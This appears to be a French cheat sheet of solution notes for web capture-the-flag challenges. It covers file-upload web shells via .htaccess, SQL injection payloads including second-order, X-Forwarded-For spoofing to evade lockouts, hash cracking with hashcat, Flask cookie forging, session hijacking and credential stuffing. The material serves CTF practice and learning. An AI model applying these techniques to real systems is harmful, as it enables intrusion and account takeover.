- **Upload** : byp4ss3d filtre les extensions d'images → déposer un `.htaccess` qui rend les PNG exécutables par PHP, puis uploader le PNG contenant le shell.
- **Header** : Crack the Gate 1 dissemble un indice ROT13 dans un commentaire HTML → décoder le commentaire puis ajouter l'en-tête d'accès développeur `<REDACTED>` à la requête.
- **Rate limit** : Crack the Gate 2 verrouille les échets répétés depuis la même source → faire varier `X-Forwarded-For` à chaque tentative pour changer l'IP perçue.
- **SQLi** : Irish-Name-Repo 2 renforce le filtre sur le mot de passe → déplacer l'injection sur le champ username (`username=admin'--`) et encoder correctement `+` et les quotes avec `--data-urlencode`.
- **JS** : dont-use-client-side valide le mot de passe uniquement dans le navigateur et charge `md5.js` comme leurre → extraire le script avec `curl -s <HOST>:<PORT>/ | sed -n '/<script/,/<\/script>/p'` et lire les comparaisons `substring` pour reconstruire la valeur attendue.
- **JS** : Client-side-again obscurcit la validation côté client → désobfusquer le JavaScript, repérer les index `substring` et reconstruire la chaîne comparée.
- **Geo** : North-South route le site selon la géolocalisation nginx → sortir par un exit node Tor islandais pour correspondre à la région autorisée.
- **SQLi** : Sql Map1 expose un login SQLite → dumper les hashes MD5 avec `UNION SELECT`, les casser avec `rockyou.txt`, puis se connecter avec des identifiants légitimes.
- **Session** : 739 — Old Sessions liste les sessions Flask actives avec leur propriétaire → s'inscrire, lire `/sessions` avec son cookie (`curl -s -b jar.txt <HOST>:<PORT>/sessions | grep -i admin`) et reprendre l'identifiant de session administrative.
- **Brute** : 743 — Fool the Lockout limite les tentatives par IP → lire `static/app.js` pour connaître la fenêtre de verrouillage, puis répartir les essais en changeant les en-têtes d'IP source (`python3 solve.py | tee run.log`).
- **SQLi** : 747 — Secret Box stocke la charge lors de l'`INSERT` puis la réutilise → récupérer le source (`curl -s <HOST>:<PORT>/source -o src.zip`), placer l'injection dans le contenu d'un secret, puis se reconnecter en administrateur pour déclencher la requête stockée.
- **Brute** : 749 — Credential Stuffing fournit un dump et un dialogue réseau → utiliser `nc` pour identifier les deux prompts et le message de succès, puis rejouer chaque paire avec un script (`python3 stuff.py | tee result.log`).
- **Hash** : 750 — Hashgate dérive l'identifiant du compte d'un simple numéro `<REDACTED>` → calculer le MD5 du numéro administrateur avec `hashlib` (pas `echo`, qui ajoute un saut de ligne) et requêter `/profile/<HASH>` avec le cookie invité.
- **SQLi** : ORDER ORDER n'erreur ni sur `username` ni sur `page` → stocker la charge dans le champ qui sera réutilisé plus tard dans une autre requête, puis déclencher l'injection de second ordre et lire le résultat.
- **Session** : 765 — No FA signe mais ne chiffre pas le cookie Flask (`base64url(payload).timestamp.hmac`) → décoder le premier segment pour lire l'empreinte de l'administrateur, la casser avec `hashcat -m 1400 -a 0 hash.txt /usr/share/wordlists/rockyou.txt`, puis forger le cookie.
- **SQLi** : Irish-Name-Repo 3 combine injection SQL et ROT13 → injecter dans le formulaire de login puis décoder la chaîne ROT13 renvoyée pour obtenir le résultat lisible.
- **SQLi** : Irish-Name-Repo 1 offre un mode `debug=1` → activer le paramètre de debug pour afficher la requête générée, puis ajuster l'injection en conséquence.
- **SQLi** : Web Gauntlet fait passer cinq filtres successifs → tester chaque round avec une charge différente et observer quel motif est bloqué avant de passer au suivant.
- **HTTP** : picobrowser n'autorise qu'un User-Agent précis → refaire la requête avec l'en-tête `User-Agent: picobrowser` puis suivre le lien `/flag` revealed dans la réponse.
